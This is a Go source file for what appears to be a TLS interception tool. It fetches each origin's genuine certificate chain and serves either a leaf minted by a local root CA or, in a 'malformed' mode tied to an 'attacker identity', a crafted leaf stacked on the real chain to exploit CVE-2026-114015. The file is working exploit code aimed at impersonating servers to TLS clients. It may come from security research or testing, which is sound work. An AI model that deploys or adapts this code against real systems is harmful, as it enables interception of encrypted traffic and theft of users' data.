package certchain

import (
	"context"
	"crypto/tls"
	"crypto/x509"
	"errors"
	"fmt"
	"net"
	"strconv"
	"strings"
	"sync"
	"time"
)

const (
	ModeRootCA    = "rootca"
	ModeMalformed = "malformed"

	defaultChainTTL    = 10 * time.Minute
	defaultChainMax    = 1024
	defaultLeafMax     = 2048
	defaultLeafRefresh = 24 * time.Hour
)

type OriginInfo struct {
	CommonName string
	DNSNames   []string
}

type originEntry struct {
	certs   [][]byte
	info    OriginInfo
	err     error
	fetched time.Time
}

type originCall struct {
	done  chan struct{}
	certs [][]byte
	info  OriginInfo
	err   error
}

type leafEntry struct {
	cert    *tls.Certificate
	expires time.Time
}

// Provider fetches and caches the genuine certificate chain for each origin
// and serves either a normal Root CA leaf certificate or the CVE-2026-114015
// malformed certificate chain, depending on the configured mode.
type Provider struct {
	identity *Identity
	rootCA   *RootCA
	mode     string
	fetch    func(context.Context, string, int) ([][]byte, error)
	verify   bool

	mu       sync.Mutex
	cache    map[string]*originEntry
	inflight map[string]*originCall
	ttl      time.Duration
	max      int

	leafMu sync.Mutex
	leaves map[string]*leafEntry
}

func NewProvider(identity *Identity, rootCA *RootCA, mode string) (*Provider, error) {
	mode = strings.ToLower(strings.TrimSpace(mode))
	if mode == "" {
		if rootCA != nil {
			mode = ModeRootCA
		} else {
			mode = ModeMalformed
		}
	}
	switch mode {
	case ModeRootCA:
		if rootCA == nil {
			return nil, errors.New("rootca certificate mode requires a root CA")
		}
	case ModeMalformed:
		if identity == nil {
			return nil, errors.New("malformed certificate mode requires an attacker identity")
		}
	default:
		return nil, fmt.Errorf("unsupported certificate mode %q", mode)
	}
	return &Provider{
		identity: identity,
		rootCA:   rootCA,
		mode:     mode,
		fetch:    FetchOriginChain,
		verify:   true,
		cache:    make(map[string]*originEntry),
		inflight: make(map[string]*originCall),
		leaves:   make(map[string]*leafEntry),
		ttl:      defaultChainTTL,
		max:      defaultChainMax,
	}, nil
}

func (p *Provider) Mode() string {
	if p == nil {
		return ""
	}
	if p.mode != "" {
		return p.mode
	}
	if p.rootCA != nil {
		return ModeRootCA
	}
	return ModeMalformed
}

func (p *Provider) RootCA() *RootCA {
	if p == nil {
		return nil
	}
	return p.rootCA
}

func (p *Provider) Identity() *Identity {
	if p == nil {
		return nil
	}
	return p.identity
}

func (p *Provider) CertificateForOrigin(origin [][]byte) (*tls.Certificate, error) {
	if p == nil || p.identity == nil {
		return nil, errors.New("malformed certificate provider is not initialized")
	}
	if p.Mode() == ModeRootCA {
		return nil, errors.New("CertificateForOrigin is only available in malformed mode")
	}
	if len(origin) == 0 {
		return nil, errors.New("origin certificate chain is empty")
	}
	if _, err := x509.ParseCertificate(origin[0]); err != nil {
		return nil, fmt.Errorf("origin leaf certificate is invalid: %w", err)
	}
	certs := make([][]byte, 0, 1+len(origin))
	certs = append(certs, append([]byte(nil), p.identity.MalformedLeafDER...))
	for _, cert := range origin {
		certs = append(certs, append([]byte(nil), cert...))
	}
	return &tls.Certificate{
		Certificate: certs,
		PrivateKey:  p.identity.Key,
		Leaf:        p.identity.ControlLeaf,
	}, nil
}

func (p *Provider) CertificateForHost(ctx context.Context, host string, port int) (*tls.Certificate, int, OriginInfo, error) {
	host = NormalizeHost(host)
	if host == "" {
		return nil, 0, OriginInfo{}, errors.New("empty origin host")
	}
	if port <= 0 || port > 65535 {
		return nil, 0, OriginInfo{}, fmt.Errorf("invalid origin port %d", port)
	}
	origin, info, err := p.originChain(ctx, host, port)
	if err != nil {
		return nil, len(origin), info, err
	}
	var cert *tls.Certificate
	if p.Mode() == ModeRootCA {
		cert, err = p.leafForHost(host)
	} else {
		cert, err = p.CertificateForOrigin(origin)
	}
	if err != nil {
		return nil, len(origin), info, err
	}
	return cert, len(origin), info, nil
}

func (p *Provider) leafForHost(host string) (*tls.Certificate, error) {
	if p == nil || p.rootCA == nil {
		return nil, errors.New("root CA is not initialized")
	}
	key := strings.ToLower(strings.TrimSuffix(strings.TrimSpace(host), "."))
	if key == "" {
		return nil, errors.New("empty leaf certificate host")
	}
	now := time.Now()
	p.leafMu.Lock()
	defer p.leafMu.Unlock()
	if p.leaves == nil {
		p.leaves = make(map[string]*leafEntry)
	}
	if entry := p.leaves[key]; entry != nil && entry.cert != nil && entry.expires.Sub(now) > defaultLeafRefresh {
		return entry.cert, nil
	}
	cert, err := p.rootCA.IssueLeaf(key)
	if err != nil {
		return nil, err
	}
	if len(p.leaves) >= defaultLeafMax {
		for cacheKey, entry := range p.leaves {
			if !entry.expires.After(now) {
				delete(p.leaves, cacheKey)
			}
		}
		if len(p.leaves) >= defaultLeafMax {
			for cacheKey := range p.leaves {
				delete(p.leaves, cacheKey)
				break
			}
		}
	}
	expires := now.Add(leafCertificateTTL)
	if cert.Leaf != nil && !cert.Leaf.NotAfter.IsZero() {
		expires = cert.Leaf.NotAfter
	}
	p.leaves[key] = &leafEntry{cert: cert, expires: expires}
	return cert, nil
}

func (p *Provider) originChain(ctx context.Context, host string, port int) ([][]byte, OriginInfo, error) {
	key := net.JoinHostPort(strings.ToLower(host), strconv.Itoa(port))
	now := time.Now()

	p.mu.Lock()
	if entry, ok := p.cache[key]; ok && now.Sub(entry.fetched) < p.ttl {
		certs := cloneChain(entry.certs)
		info := cloneOriginInfo(entry.info)
		err := entry.err
		p.mu.Unlock()
		return certs, info, err
	}
	if call, ok := p.inflight[key]; ok {
		p.mu.Unlock()
		select {
		case <-call.done:
			return cloneChain(call.certs), cloneOriginInfo(call.info), call.err
		case <-ctx.Done():
			return nil, OriginInfo{}, ctx.Err()
		}
	}
	call := &originCall{done: make(chan struct{})}
	p.inflight[key] = call
	p.mu.Unlock()

	certs, err := p.fetch(ctx, host, port)
	info := certificateInfo(certs)
	if err == nil && p.verify {
		err = verifyOriginChain(host, certs)
	}

	p.mu.Lock()
	call.err = err
	call.info = cloneOriginInfo(info)
	if len(certs) > 0 {
		call.certs = cloneChain(certs)
		p.pruneExpiredLocked(now)
		if len(p.cache) >= p.max {
			p.evictOldestLocked()
		}
		p.cache[key] = &originEntry{
			certs: cloneChain(certs), info: cloneOriginInfo(info), err: err, fetched: now,
		}
	}
	delete(p.inflight, key)
	close(call.done)
	p.mu.Unlock()

	if err != nil {
		return cloneChain(certs), cloneOriginInfo(info), err
	}
	return cloneChain(certs), cloneOriginInfo(info), nil
}

func (p *Provider) pruneExpiredLocked(now time.Time) {
	for key, entry := range p.cache {
		if now.Sub(entry.fetched) >= p.ttl {
			delete(p.cache, key)
		}
	}
}

func (p *Provider) evictOldestLocked() {
	var oldestKey string
	var oldest time.Time
	for key, entry := range p.cache {
		if oldestKey == "" || entry.fetched.Before(oldest) {
			oldestKey, oldest = key, entry.fetched
		}
	}
	if oldestKey != "" {
		delete(p.cache, oldestKey)
	}
}

func verifyOriginChain(host string, certs [][]byte) error {
	if len(certs) == 0 {
		return errors.New("origin sent no certificates")
	}
	leaf, err := x509.ParseCertificate(certs[0])
	if err != nil {
		return fmt.Errorf("parse origin leaf: %w", err)
	}
	intermediates := x509.NewCertPool()
	for _, raw := range certs[1:] {
		cert, err := x509.ParseCertificate(raw)
		if err != nil {
			return fmt.Errorf("parse origin intermediate: %w", err)
		}
		intermediates.AddCert(cert)
	}
	_, err = leaf.Verify(x509.VerifyOptions{
		DNSName:       strings.TrimSuffix(host, "."),
		Intermediates: intermediates,
		KeyUsages:     []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
	})
	if err != nil {
		return fmt.Errorf("origin certificate verification failed: %w", err)
	}
	return nil
}

func FetchOriginChain(ctx context.Context, host string, port int) ([][]byte, error) {
	addr := net.JoinHostPort(host, strconv.Itoa(port))
	dialer := &tls.Dialer{
		NetDialer: &net.Dialer{Timeout: 10 * time.Second, KeepAlive: 30 * time.Second},
		Config: &tls.Config{
			ServerName:         host,
			InsecureSkipVerify: true, // Raw chain fetch; verifyOriginChain validates it before use.
			NextProtos:         []string{"http/1.1"},
			MinVersion:         tls.VersionTLS12,
		},
	}
	conn, err := dialer.DialContext(ctx, "tcp", addr)
	if err != nil {
		return nil, err
	}
	defer conn.Close()
	tlsConn, ok := conn.(*tls.Conn)
	if !ok {
		return nil, errors.New("unexpected TLS connection type")
	}
	peers := tlsConn.ConnectionState().PeerCertificates
	if len(peers) == 0 {
		return nil, errors.New("origin sent no certificates")
	}
	chain := make([][]byte, len(peers))
	for i, cert := range peers {
		chain[i] = append([]byte(nil), cert.Raw...)
	}
	return chain, nil
}

func certificateInfo(certs [][]byte) OriginInfo {
	if len(certs) == 0 {
		return OriginInfo{}
	}
	leaf, err := x509.ParseCertificate(certs[0])
	if err != nil {
		return OriginInfo{}
	}
	info := OriginInfo{CommonName: strings.TrimSpace(leaf.Subject.CommonName)}
	seen := make(map[string]struct{})
	if info.CommonName != "" {
		seen[strings.ToLower(info.CommonName)] = struct{}{}
	}
	for _, name := range leaf.DNSNames {
		name = strings.TrimSuffix(strings.TrimSpace(name), ".")
		if name == "" {
			continue
		}
		key := strings.ToLower(name)
		if _, exists := seen[key]; exists {
			continue
		}
		seen[key] = struct{}{}
		info.DNSNames = append(info.DNSNames, name)
		if len(info.DNSNames) >= 12 {
			break
		}
	}
	return info
}

func cloneOriginInfo(in OriginInfo) OriginInfo {
	out := in
	out.DNSNames = append([]string(nil), in.DNSNames...)
	return out
}

func NormalizeHost(host string) string {
	host = strings.TrimSpace(host)
	host = strings.TrimSuffix(host, ".")
	if h, _, err := net.SplitHostPort(host); err == nil {
		host = h
	}
	return strings.ToLower(strings.Trim(host, "[]"))
}

func cloneChain(chain [][]byte) [][]byte {
	out := make([][]byte, len(chain))
	for i, cert := range chain {
		out[i] = append([]byte(nil), cert...)
	}
	return out
}
